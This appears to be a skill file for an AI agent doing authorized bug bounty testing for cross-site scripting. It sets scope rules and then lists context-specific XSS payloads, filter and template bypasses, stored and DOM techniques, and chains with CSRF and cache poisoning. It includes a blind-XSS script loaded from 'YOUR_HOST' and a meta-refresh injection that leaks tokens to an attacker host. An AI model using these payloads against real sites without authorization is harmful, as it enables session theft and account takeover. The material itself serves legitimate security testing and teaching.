---
name: bugbounty-xss
description: >
  Cross-site scripting (XSS) testing for authorized targets. Use for reflected, stored, blind and DOM XSS, client-side template injection, and proving XSS impact.
---

# Bug bounty: cross-site scripting

## Scope rule

Test only targets the user is authorized to test. Read the program's rules first. If scope is unclear, ask
before sending traffic. Use the user's own test accounts, read the least data that proves impact, and do not
run denial-of-service or destructive tests.

## What to look for

- Anything that comes back in a page: search terms, error text passed in a parameter, names, comments, profile fields, URL paths and fragments. (Bootcamp pp.143-144, 146-147; Playbook 1 pp.179-181)
- Fields the UI restricts, such as dropdowns and number inputs. Put the marker in through the proxy, because the limit may exist only in the browser. (Bootcamp p.147)
- Parameter names that often reflect: `q`, `s`, `search`, `id`, `lang`, `keyword`, `query`, `page`, `view`, `type`, `name`, `url`, `email`. Archived URLs are a quick source; `msg=` is another good lead. (Tips image 18; Playbook 1 p.103)
- Hidden parameters. Collect variable names from the page's JavaScript and send each one as a GET parameter with a marker value. (Tips image 29)
- Alternate output formats. If the HTML view encodes correctly, request the same feature as `.csv` or another extension the backend supports; a less-tested renderer may return the input raw. (Hackerish pp.28, 31)
- Writes made by POST, PUT or DELETE whose values are later shown to others, such as a username on a member list. (Playbook 1 pp.181-182; Playbook 2 pp.108-109)
- Mobile sign-up and profile forms: the app may store what the website filters. Capture the first launch, because some requests are sent only once. (Zseano pp.40, 46, 63-64)
- Data imported from a linked social account, such as an album name. (Zseano pp.41-42)
- Uploaded filenames shown on a page: put the markup in the `filename` value. (Zseano p.28)
- Metadata of uploaded files. If the page shows an image's author or description, set that field with `exiftool` and upload. (Brute XSS p.11)
- The URL path. A PHP form that posts to its own address (`PHP_SELF`) reflects anything added after the script name: `/page.php/"><svg onload=alert(1)>`. (Brute XSS p.12)
- Database error pages that echo the query: add a quote or backslash to the payload to trigger the error. (Brute XSS p.13)
- Markdown fields: try a link with a `javascript:` target, in inline and reference form. (Brute XSS p.12)
- SVG uploads (see Stored and blind) and old API documentation pages. Swagger UI had XSS through its `url` parameter, both directly and through a remote spec file. Check the version first. (Playbook 2 pp.178-179)

## Context-driven testing

1. Send a unique, letters-only marker to one input at a time, including headers such as User-Agent. Find every reflection in the response source and the rendered DOM. (Bootcamp pp.147-148; Tips image 38)
2. Probe the special characters: `>'<"//:=;!--`. Record which survive, which are encoded and which are removed. Build the payload from the survivors instead of spraying a list. (Bootcamp p.151; Tips image 38)
3. Test each reflection separately. One value can be encoded in the page text and raw inside an attribute on the same page. (Playbook 2 pp.104-105; Tips image 62)
4. Choose by context:

| Where the input lands | What to try | Source |
|---|---|---|
| HTML text | `<svg/onload=alert(document.domain)>` or `<img src=x onerror=alert(1)>` | Bootcamp p.150; Tips image 38 |
| Quoted attribute, `<` and `>` allowed | Close the quote and the tag: `"><img src=x onerror=alert(1)>` | Bootcamp pp.149-150; Playbook 2 p.105 |
| Quoted attribute, `<` and `>` encoded | Stay in the tag: `" autofocus onfocus=alert(1) x="` | Playbook 2 pp.106-108; Tips image 62 |
| `href`, or `iframe src` | `javascript:alert(1)` | Bootcamp pp.148-150, 152 |
| JavaScript string, quote escaped but backslash is not | `\"-alert(1)//` (the app's added backslash is itself escaped) | Tips image 62 |
| JavaScript string, `<` allowed | End the block first: `</script><svg/onload=alert(1)>` | Tips image 62; Advanced XSS pp.34-35; Brute XSS p.10 |
| JavaScript string inside an event attribute, quotes encoded | `');alert(1);//` or its entity form `&#39;);alert(1);//`, since the browser decodes entities before running the handler. The plain form needs `'` to be left unencoded; the entity form needs `&` to be. | Zseano p.46; entity form Brute XSS p.31 |
| JavaScript string, quotes usable | Join with an operator so the line stays valid: `'-alert(1)-'` | Brute XSS p.27 |
| JavaScript template literal (backticks) | `${alert(1)}`; no quote needed | Brute XSS p.27 |
| HTML comment | Close it first: `--><svg onload=alert(1)>` | Brute XSS p.9 |
| Inside `title`, `textarea`, `style`, `noscript` or `iframe` | Close that element first; markup inside is only text | Brute XSS p.9 |
| XML response | A script element in the XHTML namespace: `<x:script xmlns:x="http://www.w3.org/1999/xhtml">alert(1)</x:script>`. Close a comment (`-->`) or CDATA (`]]>`) before it | Brute XSS p.37 |

   Note: the screenshot shows two backslashes in the escaped-quote input. One is right when the app escapes only quotes; count the backslashes in the real response.
   Note: Bootcamp and Playbook 2 also suggest `javascript:` in an image `src`. Current browsers do not run script from `<img src>`; use an event handler there.
5. If nothing fires, look for unclosed tags in the response and syntax or CSP errors in the browser console. (Bootcamp p.150)
   Code injected inside a function that never runs needs the function closed first and the rest repaired: `'}alert(1);{'`. If a missing variable stops the script, define it in the payload. (Brute XSS pp.27-28, 30)
6. Polyglots suit a first pass over many inputs; report a minimal payload. (Bootcamp pp.150-151; Playbook 2 p.117)
7. Try more than one browser, since supported tags and handlers differ. (Bootcamp p.149)

## Stored and blind

- **Follow the data.** Input may surface later in another page, an email, a file portal, logs or analytics, possibly only for another role or after a click or hover. Visit those places with your own test accounts before giving up. (Bootcamp p.151)
- **Submit, do not just preview.** A value can be safe in the live preview yet run in the history table once sent. In F´ GDS, the input field was harmless and the command history fired. (Spacecraft pp.171-173)
- **Find the storing request.** Look in the proxy history for the POST or PUT behind the action, then replay it alone. That shows whether the payload can be planted without the UI. (Spacecraft pp.174-176)
- **Length limits.** If a field is short, look for sibling inputs that accept more. (Spacecraft p.178)
  - Two reflections on one page can also be joined: open a quoted attribute in the first and finish the tag in the second, so the markup between them becomes the attribute's value. (Brute XSS pp.10-11)
- **Blind XSS.** The payload runs somewhere you cannot see, typically a staff or admin screen. Use a payload that calls a server you control, with a different path per field so you know which one fired: `<script src=//YOUR_HOST/ticket-subject></script>`. (Bootcamp pp.142-143, 151)
  - Places to try: contact and review forms, shipping address, cardholder name, password fields that a back office might display, and the User-Agent header. (Tips image 3)
  - Collect only the URL, time and origin. Do not capture staff cookies, page contents or screenshots unless the program allows it. `(general knowledge)`
  - Note: the hosted xsshunter.com service named in the books has closed. Self-host a listener or use one the program permits.
- **SVG upload.** SVG is XML and may contain `<script>`. Upload one as an avatar or attachment with `Content-Type: image/svg+xml`, then open the stored file's own URL. (Playbook 1 pp.183-185; Tips images 58-59)
  - If SVG is refused, try case changes (`file.Svg`) and double extensions (`file.png.svg`). (Tips images 58-59)
  - Note: script does not run when the SVG is loaded through `<img>`. The victim must open the file directly, or it must be inlined or framed. Also check the serving origin and `Content-Disposition`; a separate file domain or forced download removes most of the impact.

- **HTML through upload.** Upload a harmless extension but change the part's `Content-Type` to `text/html`. If the server stores and returns that type, the file runs as a page. (WSTG pp.228-229)
- **Missing or malformed `Content-Type`.** Browsers may guess HTML when the header is absent or has no slash. (Advanced XSS pp.22-25)
  Note: the slides describe 2013 browsers. Test the exact response in a current one; `nosniff` normally stops it.

### Where stored tests are missed

- **One marker per field.** Build it from the field name (`qz7city`, `qz7phone`), so a later sighting tells you its source. (WAHH2 p.519)
- **Finish the flow.** An order or sign-up may store the value only at the last step. (WAHH2 p.518)
- **Lists built from use.** "Popular searches" can store a term that the search page itself shows safely. (WAHH2 p.518)
- **Webmail.** Send raw messages to your own test mailbox with `sendmail -t`, since a mail client may clean the markup. Vary `Content-Type` and charset too. (WAHH2 pp.519-520)
- **Fragment that loads a file.** If `#profile` is fetched and written with `innerHTML`, point it at an uploaded image with markup in its comment, or at your own host that allows CORS. (WAHH2 pp.522-523)

## DOM

- The payload may never reach the server, so the HTTP response can look clean. Inspect the live DOM and the scripts. (Bootcamp p.144)
- **Trace source to sink.** (Playbook 2 pp.113-117; Playbook 1 p.183)
  - Sources: `location` and its `href`, `search`, `hash` and `pathname`; `document.URL`, `documentURI`, `baseURI`; `document.cookie`.
  - Sinks: `eval`, `Function`, `setTimeout` and `setInterval` with strings, `document.write`, `innerHTML`.
  - Also check `document.referrer`, `window.name`, storage and `postMessage` as sources, and `outerHTML`, `insertAdjacentHTML`, jQuery `.html()`, `dangerouslySetInnerHTML`, `v-html` and `location` assignments as sinks. `(general knowledge)`
- Match the payload to the sink: plain JavaScript for `eval`-type sinks, markup for HTML sinks. (Playbook 2 pp.113-117)
  - Other markup that fires after DOM insertion: `<details open ontoggle=alert(1)>`. (Brute XSS p.34)
  Note: `<script>` inserted through `innerHTML` does not execute. Use `<img src=x onerror=alert(1)>`.
- Message handlers: see `bugbounty-postmessage` for origin checks.
- **jQuery selector built from the URL.** `$("div[id=" + location.hash.slice(1) + "]")` can create elements in old versions, since a string containing markup was treated as HTML. (WSTG p.386)
  Note: jQuery 1.9 and later require the string to start with `<`. Record the version.
- **URL controls what is loaded.** Look for page input reaching a script `src`, `iframe src`, `object data`, stylesheet `href` or an XHR/`fetch` URL. A script `src` gives XSS directly. (WSTG pp.391-392)
  - If the fetched text goes into `innerHTML`, point the URL at your host and return markup with an `Access-Control-Allow-Origin` header for the target. The victim site's CORS policy is irrelevant here; yours is what matters. (WSTG pp.391-392, 394-395) For same-origin paths only, see client-side path traversal in `bugbounty-cspt`.
- **Why scanners miss it.** The payload may run only on one code branch, such as a user-agent test, and may never appear in the response. Read the scripts. (WSTG pp.381-382)
  Note: current browsers percent-encode `<` and `>` in `location`. The guide's `document.write(location.href)` example (p.380) needs a decoding step, such as `decodeURIComponent`, to work today.
- Prototype pollution, DOM clobbering and CSS injection: see `bugbounty-prototype-pollution`.
- **Wrapper pages that frame a URL.** A route such as `/tools/iframe?title=...&url=...` may copy `url` into `iframe.src`. Confirm in the element inspector, then try `javascript:alert(document.domain)`; it runs in the parent site's origin unless the scheme is restricted. (Spacecraft pp.181-182)

- **Script that reads the URL badly.** Many scripts search for `message=` and take all that follows, while the server filters only the `message` parameter. (WAHH2 pp.525-527)

| How the script stops reading | Send |
|---|---|
| At the end of the URL | `?message=ok&foo=PAYLOAD`, or `?message=ok#PAYLOAD`, which never reaches the server |
| At `&` or `#` | `?foomessage=PAYLOAD&message=ok`, or `#message=PAYLOAD`; the first match wins |

### Encoded, but in the wrong context

- **PHP `htmlspecialchars` without `ENT_QUOTES`** leaves `'` alone. In a single-quoted attribute try `' onmouseover=alert(document.domain) x='`. (WHA pp.188-189)
  Note: PHP 8.1 and later encode both quotes by default `(general knowledge)`.
- **Whole link under your control.** Quote encoding does nothing to `javascript:alert(document.domain)`. (WHA pp.189-190)
- **Script inside SVG.** In `<svg><script>`, entities are decoded before the script runs, so encoded quotes still break out. (WHA pp.190-191) Worked in Chrome 159; the same text in a plain `<script>` did not.
- **Stop at the sink.** Use `debugger` in the payload, for example `onerror=debugger`. The call stack in DevTools shows which code wrote your input. (WHA pp.197-199)
- **Image that becomes a page.** Put markup in the EXIF comment, then upload with the part's type set to `text/html`. It works if the app stores that type and sends it back when the file is opened. (WHA pp.206-207)

### Stored in the browser, run later

- **Web storage.** Look for code that saves the current address, a title or a search to `localStorage`, then prints it on another page. A help site did this with its breadcrumb links. (WHA pp.476-478)
- **IndexedDB.** Offline and notes apps keep shared items there. Open a share link with markup in the title, then open the list page. (WHA pp.479-482)
- **WebSocket messages.** Chat text often goes straight to `innerHTML`. Send markup in the message and in the username, using two accounts of your own. (WHA pp.493-495)
- **Loader with an allowed list.** If the page only loads content from trusted hosts, an open redirect on one of them may pass the check. (WHA p.474)

### Component props in single-page apps

- A framework component can pass one of its parameters straight to an HTML sink, so your value reaches `innerHTML` with no `innerHTML` in the app's own code. (TranSPArent pp.1-4)
- In Vue, raw HTML can be written as `v-html` or as `domProps: { innerHTML: x }` in a render function. Search for both. (TranSPArent pp.3-4)
- Note: for third-party UI components, read the library's docs and source for props that accept HTML, then put a marker like `<img src=x onerror=alert(1)>` in each one you control.

## Client-side templates

- When HTML encoding is solid but the page uses AngularJS, send `{{7*7}}`. If the page shows `49`, input is being evaluated as a template. (Playbook 2 pp.227-229; Tips image 62)
- Then `{{constructor.constructor('alert(1)')()}}`. This reaches the function constructor, because expressions run against the scope and not `window`. (Playbook 2 pp.229-230)
- Put the field name in the alert text so that one that fires later identifies itself. (Hackerish p.30)
- AngularJS 1.2 to 1.5 has a sandbox and needs a bypass for the exact version; it was removed in 1.6. (Playbook 2 pp.230-231)
  Note: this applies to AngularJS 1.x. Angular 2+ compiles templates ahead of time and does not evaluate `{{ }}` in user data by default.

## Paid report patterns

| Pattern | How to repeat it | Case |
|---|---|---|
| Reflection inside an existing script | HTML probes look encoded and harmless. Open view-source and search for your marker inside `<script>`; then `test';alert(1);'` | Shopify Wholesale, $500, H1 106293 (pp.141-143) |
| Stored in one place, fires in another | Put a marked payload in every setting, then visit every feature that reuses it: sales channels, emails, exports, admin lists | Shopify currency format, $1,000, H1 104359 (pp.143-146) |
| Second way in | The form is filtered, but import is not. Export a file, put the payload in a `name` field, import it | Google Tag Manager, $5,000 (pp.151-153) |
| Filter rewrites HTML | Give a Boolean attribute a value (`ismap='x'`). If the filter leaves `ismap=`, the next attribute becomes its value and quotes shift, exposing a later handler | Yahoo Mail, $10,000 (pp.146-149) |
| URL put into `href` | `javascript:alert(document.domain)` needs no special characters. If the click is cleaned by `onmousedown`, reach the link with Tab and press Enter | Google Images (pp.149-150) |
| `alert` silently replaced | Read the page's scripts for overrides. Use a function they forgot (`document.writeln`), and write an `<iframe src=javascript:alert(document.domain)>` to get clean copies | United Airlines (pp.153-158) |

(Real-World, pages in the table)

**Working order when a payload is reflected raw but nothing happens** (from the United case, Real-World pp.153-158):

1. Check the console for a CSP or syntax error.
2. Type `alert` in the console. If it is not `function alert() { [native code] }`, the site replaced it.
3. Prove script runs another way, such as `document.title='x'`.
4. Keep the visible part short and load the rest from the fragment: `document.writeln(decodeURI(location.hash))`.
5. Try a fresh frame, whose own `alert` is untouched. This still works in Chrome 159 (tested on a local page).

**Check the origin:** `alert(document.domain)` inside a sandboxed frame shows an empty or different domain, and then it is not XSS on the target. (Real-World p.132)

## Proving impact

- Show the origin with `alert(document.domain)` or `print()`, then demonstrate one realistic consequence on your own second account. (Playbook 2 pp.118-121)
- `HttpOnly` stops cookie reading but not the attack. Show an action performed as the victim, or a CSRF token read from the page. (Bootcamp pp.141, 154)
- **Check web storage as well as cookies.** Tokens in `localStorage` are readable by any script on the origin. Log out and in to confirm that the stored value is the session token. (Spacecraft pp.182-184)
- **Blocked exfiltration does not end the finding.** CSP `connect-src` may stop data leaving, but script can still use the token in same-origin requests. (Spacecraft pp.184-185, 188-189) Prove it with one harmless request on your own account, such as reading your profile. `(general knowledge)`
- Severity depends on who is affected and how: stored beats reflected, and an admin audience beats ordinary users. State the clicks and role required. (Bootcamp p.154)
- Remove stored payloads afterwards; avoid pages where real users would trigger them. `(general knowledge)`

### HTML injection without script

Usually low, and some programs refuse it. (Real-World pp.105, 116-117) Report it when one of these applies:

- **Encoded input is decoded.** If `<h1>` is stripped, send `&#60;h1&#62;`. Coinbase decoded it in reviews, $200, H1 104543. (Real-World pp.107-109)
- **Error text from the URL.** Change `?error=access_denied` to your own sentence. $250, H1 111094. (Real-World pp.115-117) Try markup next: it may be full XSS.
- **Open quote that swallows the page.** An injected `<meta http-equiv="refresh" content='0;url=https://YOUR_HOST/?x=` sends everything up to the next `'`, tokens included. Two injection points are needed: the tag, and a later quote. HackerOne paid $500 for the quote alone, H1 110578. (Real-World pp.111-113)
  Note: Chrome blocks some URLs that contain both a line break and `<`, so test in a current browser.
- **Retest the fix.** Yaworski read the report above, tried `[test](http://x "a ismap="b" y="c"")` on the new Markdown code and earned another $500, H1 112935. Follow disclosed reports and probe each fix within days. (Real-World pp.113-115)

### Awkward delivery

- **POST only.** Try the request as GET. If that fails it is still exploitable, because another site can submit a form. The reverse helps as well: a filter may watch only the query string. (WAHH2 pp.510-511)
- **Payload in a cookie.** Send the same name as a query or body parameter. Otherwise look for a feature that sets the cookie, or a sibling domain where you can. (WAHH2 p.511)
- **Payload in `Referer`.** Link from your page, with the payload in your URL. (WAHH2 p.511)
  Note: browsers now send only the origin cross-site unless your page sets `referrer` to `unsafe-url`, and they percent-encode `<`, `>` and quotes.
- **JSON or XML request.** First resend it as `text/plain`. If the app refuses that, a cross-site attack is unlikely, so stop early. (WAHH2 pp.513-514)
- **Reflected in XML.** `<a xmlns:a='http://www.w3.org/1999/xhtml'><a:body onload='alert(1)'/></a>` ran in Chrome 159 (tested). (WAHH2 p.515)
- **Found before login.** Still serious: script can stay in a full-page frame until the victim logs in, and more people can be reached. (WAHH2 pp.509-510)

## False positives

- **Self-XSS:** only the victim can enter and see the value. Programs usually reject it unless you find a delivery path. (Bootcamp p.145)
- Reflection in a JSON or plain-text response that the browser does not render as HTML. Check `Content-Type` and `nosniff`. `(general knowledge)`
- **Relative path overwrite:** a page in quirks mode with a relative stylesheet and a reflected path may parse itself as CSS. Usually only cosmetic, so low severity. (Playbook 2 pp.245-249)

## Chains

- **Self-XSS + CSRF:** if the field's update request lacks CSRF protection, plant the payload in the victim's account. (Bootcamp pp.197-198) See `bugbounty-csrf`.
- **Unkeyed header XSS + cache:** a header reflected in a cacheable response, but absent from the cache key, reaches other visitors. (Playbook 2 pp.189-193) Always add a unique query parameter so only your own cache entry is affected. `(general knowledge)`
- **XSS + CSRF token:** script on the page can read the token and send valid requests. (Bootcamp pp.154, 196)
- **XSS + a built-in code feature:** if the victim's role can run scripts, jobs or plugins, XSS may reach code execution on the server. See Chains in `bugbounty-rce`. (Spacecraft pp.185-193)
- **XSS on one subdomain:** check whether session cookies are scoped to the parent domain. (Bootcamp p.334)

- **Self-only stored XSS + login CSRF:** log the victim in to *your* account, where the payload waits. It then runs in the site's origin. Works also by planting your session cookie. (WAHH2 pp.543-544, 573) State clearly what it reaches, since the victim's own session was replaced. `(general knowledge)`
- **Self-only stored XSS + access flaw:** if you can edit another user's field, the payload reaches them. (WAHH2 p.486)

## Citations

Page numbers are PDF pages. Lines marked `Note:` or `(general knowledge)` do not come from a source.
Payloads were not run against a live app, so verify them.

- Bootcamp = Bug Bounty Bootcamp (Vickie Li)
- Playbook 1 = Bug Bounty Playbook 1 (Ghostlulz)
- Playbook 2 = Bug Bounty Playbook 2 (Ghostlulz)
- Hackerish
- Tips (screenshots, by image number)
- Zseano = Zseano's methodology
- Spacecraft = Spacecraft Hacker's Handbook (Olchawa and Starcik)
- WSTG = OWASP Web Security Testing Guide 4.2 (CC BY-SA)
- Advanced XSS (Golubovic)
- Brute XSS = Brute XSS Cheat Sheet
- Real-World = Real-World Bug Hunting (Peter Yaworski), 458-page PDF
- WAHH2 = The Web Application Hacker's Handbook, 2nd edition (Stuttard, Pinto, 2011), 914-page PDF
- WHA = Web Hacking Arsenal (Rafay Baloch, CRC Press, 2025), 578-page PDF
- TranSPArent = TranSPArent: taint-style vulnerability detection in single page applications (Diwangkara and Cao, paper)

## Related skills

`bugbounty-xss-bypass`, `bugbounty-csrf`, `bugbounty-clickjacking`, `bugbounty-cors`, `bugbounty-postmessage`, `bugbounty-open-redirect`, `bugbounty-prototype-pollution`, `bugbounty-cspt`
